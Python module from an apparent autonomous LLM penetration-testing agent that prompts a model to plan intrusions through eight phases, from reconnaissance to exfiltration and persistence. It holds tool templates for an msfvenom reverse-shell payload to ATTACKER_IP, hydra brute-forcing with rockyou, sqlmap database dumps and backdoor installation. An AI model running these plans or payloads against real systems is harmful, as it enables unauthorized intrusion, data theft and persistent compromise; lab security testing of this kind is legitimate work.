"""
Planner: Phase-aware LLM attack strategist.

Generates structured pentest plans using PTES methodology with 8 formal phases.
Each phase has its own tool allowlist, success criteria, and advancement trigger.
The knowledge base is injected into every prompt so the planner has full context.
"""

from __future__ import annotations

import json
import re
from collections import deque
from typing import Any

from loguru import logger
from pydantic import BaseModel, Field

from attacker.api_manager import APIManager


# JSON repair helpers

_JSON_ARRAY_RE = re.compile(r"\[.*\]", re.DOTALL)
_JSON_OBJ_RE = re.compile(r"\{[^{}]*\}")  # naive single-level object extractor


def _extract_json_array(raw: str) -> str:
    """Extract the first JSON array from text, stripping markdown fences and surrounding prose."""
    # Find first '[' and last ']' to bound the array
    start = raw.find("[")
    end = raw.rfind("]")
    if start != -1 and end != -1 and end > start:
        return raw[start:end + 1]
    # Fallback: regex
    m = _JSON_ARRAY_RE.search(raw)
    if m:
        return m.group(0)
    return raw.strip()


def _repair_truncated_json(raw: str) -> str:
    """Attempt to repair a truncated JSON array by closing open braces/brackets.
    Does NOT guarantee validity but raises chances for json.loads to succeed."""
    raw = raw.strip()
    if not raw:
        return raw
    # If it ends mid-string (no closing quote), try to snip back to last complete object
    if raw.endswith('"'):
        # Might be complete string end; leave it
        pass
    elif raw[-1] not in ("}", "]"):
        # Truncated: try to find last complete object and close array
        # Search backwards for the last "}\n," or "}"
        last_obj = raw.rfind("}")
        if last_obj != -1:
            raw = raw[:last_obj + 1] + "]"
        else:
            raw = raw + "]"
    return raw


def _repair_unquoted_keys(raw: str) -> str:
    """Repair JSON with unquoted object keys produced by small/cheap LLMs.
    e.g.  {step: 1, action: "x"}  ->  {"step": 1, "action": "x"}
    Only targets keys immediately after { or , to avoid corrupting string values.
    """
    # Match an unquoted word immediately after { or , (with optional whitespace)
    # and followed by :; this is almost certainly a JSON object key.
    return re.sub(r'([{,]\s*)([a-zA-Z_][a-zA-Z0-9_]*)\s*:', r'\1"\2":', raw)


def _repair_trailing_commas(raw: str) -> str:
    """Remove trailing commas before } or ], common cheap-LLM mistake."""
    raw = re.sub(r",(\s*[}\]])", r"\1", raw)
    return raw


def _extract_json_objects(raw: str) -> list[dict]:
    """Last-resort: extract individual {..} objects with a naive regex and parse each."""
    objects = []
    for m in re.finditer(r"\{[^{}]*\}", raw):
        try:
            obj = json.loads(m.group(0))
            if isinstance(obj, dict):
                objects.append(obj)
        except Exception:
            continue
    return objects


_FALLBACK_BY_PHASE: dict[str, tuple[str, dict, str]] = {
    "recon":           ("nmap",        {"target": "TARGET", "args": ["-sV", "-p-"]}, "Open ports and service versions"),
    "scan":            ("nmap",        {"target": "TARGET", "args": ["-sV", "-O", "-p-"]}, "Detailed service/OS fingerprint"),
    "enumeration":     ("gobuster",    {"url": "http://TARGET", "wordlist": "/usr/share/wordlists/dirb/common.txt"}, "Web paths discovered"),
    "exploitation":    ("searchsploit",{"query": "TARGET"}, "Available exploits for identified services"),
    "post_exploitation":("linpeas",   {}, "Privilege escalation opportunities"),
    "exfiltration":    ("curl",        {"url": "http://TARGET", "method": "GET", "headers": {}, "body": ""}, "Sensitive data extracted"),
    "persistence":     ("msfvenom",    {"payload": "linux/x86/shell_reverse_tcp", "lhost": "ATTACKER", "lport": 4444, "output_format": "elf"}, "Persistence payload generated"),
    "report":          ("manual",      {"description": "Compile pentest findings into structured report"}, "Final report"),
}


def _fallback_plan(phase: str, target_ip: str) -> list[PlanStep]:
    """Return a phase-appropriate default step so the agent never gets an empty plan."""
    tool, params, expected = _FALLBACK_BY_PHASE.get(phase, _FALLBACK_BY_PHASE["recon"])
    params = {k: (v.replace("TARGET", target_ip) if isinstance(v, str) else v)
              for k, v in params.items()}
    return [
        PlanStep(
            step=1,
            phase=phase,
            action=f"[Fallback] Default {phase} step against {target_ip}",
            tool=tool,
            params=params,
            expected_output=expected,
            advances_phase=False,
            confidence=0.3,
        )
    ]


def fallback_plan_for_phase(phase: str, target_ip: str) -> list[PlanStep]:
    return _fallback_plan(phase, target_ip)


class PlanStep(BaseModel):
    step: int
    phase: str = "recon"
    action: str
    tool: str
    params: dict[str, Any] = Field(default_factory=dict)
    expected_output: str
    advances_phase: bool = False    # set True if success should trigger phase transition
    confidence: float = 0.0         # LLM certainty this step will succeed (0.0-1.0)


# Phase definitions

PHASES = {
    "recon": {
        "description": "Passive and active reconnaissance. Gather OSINT, DNS, subdomains, live hosts.",
        "tools": ["whois", "dig", "subfinder", "theHarvester", "arp_scan", "masscan", "nmap", "curl", "manual"],
        "next": "scan",
        "criteria": "At least one live host confirmed or port map obtained.",
    },
    "scan": {
        "description": "Deep port and service scanning. OS detection, banner grabbing, version fingerprinting.",
        "tools": ["nmap", "masscan", "nc_probe", "tcpdump", "manual"],
        "next": "enumeration",
        "criteria": "Open ports + service versions identified.",
    },
    "enumeration": {
        "description": "Service-level enumeration. Web paths, CMS detection, SMB shares, SNMP, WAF, forms.",
        "tools": ["nikto", "gobuster", "ffuf", "wfuzz", "whatweb", "enum4linux", "smbclient", "cewl", "curl", "wget_spider", "manual"],
        "next": "exploitation",
        "criteria": "Attack surface mapped: web paths, technologies, potential injection points.",
    },
    "exploitation": {
        "description": "Active exploitation. SQLi, XSS, command injection, brute force, public exploits.",
        "tools": ["sqlmap", "hydra", "medusa", "commix", "xsser", "searchsploit", "msfconsole", "wfuzz", "curl", "manual"],
        "next": "post_exploitation",
        "criteria": "At least one shell, credential, or data access obtained.",
    },
    "post_exploitation": {
        "description": "Privilege escalation, lateral movement enumeration, local recon inside target.",
        "tools": ["linpeas", "curl", "nmap", "nc_probe", "msfconsole", "manual"],
        "next": "exfiltration",
        "criteria": "Privilege level determined. Internal hosts/paths discovered.",
    },
    "exfiltration": {
        "description": "Data extraction. Database dumps, file downloads, credential harvesting, config files.",
        "tools": ["sqlmap_dump", "curl", "wget_recursive", "msfconsole", "manual"],
        "next": "persistence",
        "criteria": "Sensitive data retrieved (DB tables, files, configs, hashes).",
    },
    "persistence": {
        "description": "Backdoor installation. Web shells, cron jobs, SSH keys, msfvenom payloads.",
        "tools": ["msfvenom", "curl", "msfconsole", "manual"],
        "next": "report",
        "criteria": "Persistence mechanism installed and verified.",
    },
    "report": {
        "description": "Compile findings into a structured penetration test report.",
        "tools": ["manual"],
        "next": None,
        "criteria": "All findings documented.",
    },
}

_TOOL_LIST = ", ".join(sorted({
    t for phase in PHASES.values() for t in phase["tools"]
}))

_TOOL_PARAMS = {
    "nmap": '{"target": "IP", "args": ["-sV", "-O", "-p-"]}',
    "masscan": '{"target": "IP", "ports": "1-65535", "rate": 500}',
    "arp_scan": '{"network": "192.168.0.0/24"}',
    "nc_probe": '{"host": "IP", "port": 22}',
    "whois": '{"target": "domain or IP"}',
    "dig": '{"domain": "example.com", "record_type": "MX"}',
    "subfinder": '{"domain": "example.com"}',
    "theHarvester": '{"domain": "example.com", "sources": "google,bing"}',
    "whatweb": '{"url": "http://target"}',
    "nikto": '{"target": "http://target", "args": ["-Tuning", "x"]}',
    "gobuster": '{"url": "http://target", "wordlist": "/usr/share/wordlists/dirb/common.txt"}',
    "ffuf": '{"url": "http://target/FUZZ", "wordlist": "/path/to/wordlist"}',
    "wfuzz": '{"url": "http://target/FUZZ", "wordlist": "/path/to/wordlist"}',
    "enum4linux": '{"target": "IP"}',
    "smbclient": '{"target": "IP", "share": "IPC$"}',
    "cewl": '{"url": "http://target", "depth": 2}',
    "curl": '{"url": "http://target/page", "method": "POST", "headers": {}, "body": "data"}',
    "wget_spider": '{"url": "http://target", "depth": 2}',
    "wget_recursive": '{"url": "http://target", "depth": 3, "output_dir": "/tmp/exfil"}',
    "sqlmap": '{"url": "http://target/page?id=1", "params": ["--dbs", "--level=3"]}',
    "sqlmap_dump": '{"url": "http://target/page?id=1", "db": "dvwa", "table": "users"}',
    "hydra": '{"target": "http://target", "service": "http-post-form", "params": ["/wp-login.php:log=^USER^&pwd=^PASS^:F=incorrect", "-L", "/usr/share/wordlists/users.txt", "-P", "/usr/share/wordlists/rockyou.txt"]}',
    "medusa": '{"target": "IP", "service": "ssh", "userlist": "/path", "passlist": "/path"}',
    "commix": '{"url": "http://target/page?cmd=id"}',
    "xsser": '{"url": "http://target/page?q=test"}',
    "searchsploit": '{"query": "Apache 2.4.41"}',
    "msfconsole": '{"resource_commands": ["use exploit/...", "set RHOSTS IP", "run", "exit"]}',
    "msfvenom": '{"payload": "linux/x86/shell_reverse_tcp", "lhost": "ATTACKER_IP", "lport": 4444, "output_format": "elf"}',
    "linpeas": '{}',
    "tcpdump": '{"interface": "eth0", "filter_str": "tcp port 80", "duration_s": 30}',
    "manual": '{"description": "Manual action or note to record"}',
}

_SYSTEM_PROMPT_TEMPLATE = """\
You are an expert penetration tester operating inside an isolated lab environment.
You follow the PTES methodology with 8 phases.
{persona_block}
CURRENT PHASE: {phase}
PHASE OBJECTIVE: {phase_description}
AVAILABLE TOOLS THIS PHASE: {phase_tools}
PHASE ADVANCEMENT CRITERIA: {phase_criteria}

Tool → params mapping (current phase only):
{phase_tool_params}
Other tools exist for different phases; you will see them when the phase changes.

RULES:
1. Output ONLY a valid JSON array. No markdown, no prose, no explanation.
2. Each step: {{"step": int, "phase": str, "action": str, "tool": str, "params": dict, "expected_output": str, "advances_phase": bool, "confidence": float}}
3. advances_phase=true on the step whose success should trigger moving to the next phase.
4. Include a 'confidence' field (0.0-1.0) for each step indicating your certainty this step will succeed.
5. Use knowledge base context to avoid repeating already-tried approaches.
6. Maximum 8 steps per plan — prefer depth over breadth.
7. Prefer the most impactful technique given the current knowledge.
8. If credentials are known, use them. If paths are known, target them.

REQUIRED OUTPUT FORMAT (copy exactly, replace values):
[{{"step": 1, "phase": "{phase}", "action": "Describe what this step does", "tool": "nmap", "params": {{"target": "TARGET_IP", "args": ["-sV"]}}, "expected_output": "List of open ports", "advances_phase": false, "confidence": 0.8}}]
"""


# Parse-quality telemetry
_PARSE_CALLS: int = 0
_PARSE_FAILURES: int = 0
_PARSE_WINDOW: deque[int] = deque(maxlen=200)


def get_re_prompt_rate() -> float:
    """Fraction of LLM responses that failed primary JSON parsing (0.0 = perfect)."""
    return sum(_PARSE_WINDOW) / max(1, len(_PARSE_WINDOW))


def reset_parse_telemetry() -> None:
    global _PARSE_CALLS, _PARSE_FAILURES
    _PARSE_CALLS = 0
    _PARSE_FAILURES = 0
    _PARSE_WINDOW.clear()


class Planner:

    _FENCE_RE = re.compile(r"^```[a-zA-Z]*\s*$", re.MULTILINE)

    def __init__(self, api_manager: APIManager, plan_update_frequency: int = 3):
        self.api = api_manager
        self.plan_update_frequency = plan_update_frequency
        self._last_usage_prompt_tokens = 0
        self._last_usage_completion_tokens = 0
        self.persona: str = ""  # set by runner for prompt rotation; empty = default style

    def consume_last_usage(self) -> dict[str, int]:
        usage = {
            "prompt_tokens": int(self._last_usage_prompt_tokens or 0),
            "completion_tokens": int(self._last_usage_completion_tokens or 0),
        }
        self._last_usage_prompt_tokens = 0
        self._last_usage_completion_tokens = 0
        return usage

    def _build_system_prompt(self, phase: str) -> str:
        p = PHASES.get(phase, PHASES["recon"])
        tool_params = "\n".join(
            f"  {t}: {_TOOL_PARAMS[t]}" for t in p["tools"] if t in _TOOL_PARAMS
        )
        persona_block = f"\nATTACKER STYLE: {self.persona}\n" if self.persona else ""
        return _SYSTEM_PROMPT_TEMPLATE.format(
            phase=phase,
            phase_description=p["description"],
            phase_tools=", ".join(p["tools"]),
            phase_criteria=p["criteria"],
            phase_tool_params=tool_params,
            persona_block=persona_block,
        )

    @staticmethod
    def _normalize_phase_name(raw_phase: str | None, default_phase: str) -> str:
        value = str(raw_phase or "").strip().lower().replace("-", "_")
        aliases = {
            "enum": "enumeration",
            "exploit": "exploitation",
            "post_exploit": "post_exploitation",
            "post_exploitation": "post_exploitation",
            "persist": "persistence",
        }
        return aliases.get(value, value or default_phase)

    @staticmethod
    def _normalize_tool_name(raw_tool: str | None) -> str:
        value = str(raw_tool or "").strip()
        aliases = {
            "theharvester": "theHarvester",
            "arp-scan": "arp_scan",
            "nc": "nc_probe",
            "wget": "wget_recursive",
        }
        return aliases.get(value.lower(), value)

    def _sanitize_steps(
        self,
        steps: list[PlanStep],
        phase: str,
        target_ip: str,
    ) -> list[PlanStep]:
        allowed_tools = set(PHASES.get(phase, PHASES["recon"])["tools"])
        sanitized: list[PlanStep] = []
        for idx, step in enumerate(steps, start=1):
            step.phase = self._normalize_phase_name(step.phase, phase)
            if step.phase != phase:
                step.phase = phase
            step.tool = self._normalize_tool_name(step.tool)
            if step.tool not in allowed_tools:
                if "manual" not in allowed_tools:
                    continue
                description = step.action or f"Manual fallback for {phase}"
                step.tool = "manual"
                step.params = {"description": description}
                step.expected_output = step.expected_output or "Manual note"
            step.step = idx
            step.confidence = max(0.0, min(1.0, step.confidence))
            sanitized.append(step)
        if sanitized:
            return sanitized
        logger.warning(f"[Planner] No valid step survived sanitization for phase={phase}")
        return _fallback_plan(phase, target_ip)

    async def generate_plan(
        self,
        target_ip: str,
        scope: str,
        mission: str,
        phase: str = "recon",
        kb_context: str = "",
    ) -> list[PlanStep]:
        user_prompt = (
            f"Target: {target_ip}\n"
            f"Scope: {scope}\n"
            f"Mission: {mission}\n\n"
            f"{kb_context}\n\n"
            f"Generate a {phase.upper()} phase plan as a JSON array of steps."
        )
        return await self._call_llm(user_prompt, phase)

    async def update_plan(
        self,
        plan: list[PlanStep],
        analysis: dict[str, Any],
        kb_context: str = "",
        phase: str = "recon",
    ) -> list[PlanStep]:
        user_prompt = (
            f"Current remaining plan:\n{json.dumps([s.model_dump() for s in plan], indent=2)}\n\n"
            f"Latest analysis:\n{json.dumps(analysis, indent=2)}\n\n"
            f"{kb_context}\n\n"
            "Update the plan based on findings. Return ONLY a JSON array of steps."
        )
        return await self._call_llm(user_prompt, phase)

    async def _call_llm(self, user_prompt: str, phase: str) -> list[PlanStep]:
        global _PARSE_CALLS, _PARSE_FAILURES
        messages = [
            {"role": "system", "content": self._build_system_prompt(phase)},
            {"role": "user", "content": user_prompt},
        ]
        logger.info(f"[Planner] Requesting plan for phase={phase}")
        resp = await self.api.chat(
            messages,
            temperature=self.api.temp_or(0.3),
            max_tokens=self.api.max_tokens_or(4096),
        )
        self._last_usage_prompt_tokens = int(resp.usage_prompt_tokens or 0)
        self._last_usage_completion_tokens = int(resp.usage_completion_tokens or 0)
        raw = self._strip_fences(resp.content.strip())
        target_match = re.search(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", user_prompt)
        fallback_target = target_match.group(0) if target_match else "127.0.0.1"

        # Repair unquoted object keys produced by small LLMs (e.g. Groq llama-3.1-8b)
        raw = _repair_unquoted_keys(raw)

        _PARSE_CALLS += 1
        _PARSE_WINDOW.append(0)

        # Parsing attempt 1: direct json.loads + single-dict wrap
        try:
            data = json.loads(raw)
            if isinstance(data, dict):
                # LLM returned a single step object instead of an array; wrap it
                logger.debug("[Planner] Single object detected, wrapping in array")
                data = [data]
            if not isinstance(data, list):
                raise ValueError("Not a JSON array")
            steps = self._sanitize_steps(
                [PlanStep.model_validate(item) for item in data],
                phase,
                fallback_target,
            )
            logger.info(f"[Planner] {len(steps)} step(s) for phase={phase}")
            return steps
        except Exception:
            pass  # Fall through to recovery

        # Parsing attempt 2: extract bounded array
        extracted = _extract_json_array(raw)
        if extracted != raw:
            logger.debug(f"[Planner] Attempting bounded extraction (len={len(extracted)})")
            try:
                data = json.loads(_repair_trailing_commas(_repair_unquoted_keys(extracted)))
                if isinstance(data, list):
                    steps = self._sanitize_steps(
                        [PlanStep.model_validate(item) for item in data],
                        phase,
                        fallback_target,
                    )
                    logger.info(f"[Planner] {len(steps)} step(s) for phase={phase} (bounded extract)")
                    return steps
            except Exception:
                pass

        # Parsing attempt 3: repair truncated array
        repaired = _repair_truncated_json(extracted)
        if repaired != extracted:
            logger.debug(f"[Planner] Attempting truncated repair (len={len(repaired)})")
            try:
                data = json.loads(_repair_trailing_commas(_repair_unquoted_keys(repaired)))
                if isinstance(data, list):
                    steps = self._sanitize_steps(
                        [PlanStep.model_validate(item) for item in data],
                        phase,
                        fallback_target,
                    )
                    logger.info(f"[Planner] {len(steps)} step(s) for phase={phase} (repaired)")
                    return steps
            except Exception:
                pass

        # Parsing attempt 4: extract individual objects
        objects = _extract_json_objects(repaired)
        if objects:
            logger.debug(f"[Planner] Attempting object extraction ({len(objects)} objects)")
            try:
                steps = self._sanitize_steps(
                    [PlanStep.model_validate(item) for item in objects],
                    phase,
                    fallback_target,
                )
                logger.info(f"[Planner] {len(steps)} step(s) for phase={phase} (object extract)")
                return steps
            except Exception:
                pass

        # Failure
        _PARSE_FAILURES += 1
        if _PARSE_WINDOW:
            _PARSE_WINDOW[-1] = 1
        rate = get_re_prompt_rate()
        logger.error(
            f"[Planner] All parse attempts failed for phase={phase} "
            f"(re_prompt_rate={rate:.1%} over {len(_PARSE_WINDOW)} recent calls, "
            f"totals={_PARSE_FAILURES}/{_PARSE_CALLS}). Raw (first 800 chars):\n{raw[:800]}"
        )
        # Fallback: return a safe default plan instead of empty []
        logger.warning(f"[Planner] Returning fallback plan for phase={phase}")
        return _fallback_plan(phase, fallback_target)

    def _strip_fences(self, raw: str) -> str:
        cleaned = self._FENCE_RE.sub("", raw)
        return cleaned.strip()


def phase_tools(phase: str) -> list[str]:
    return PHASES.get(phase, PHASES["recon"])["tools"]


def next_phase(current: str) -> str | None:
    return PHASES.get(current, {}).get("next")
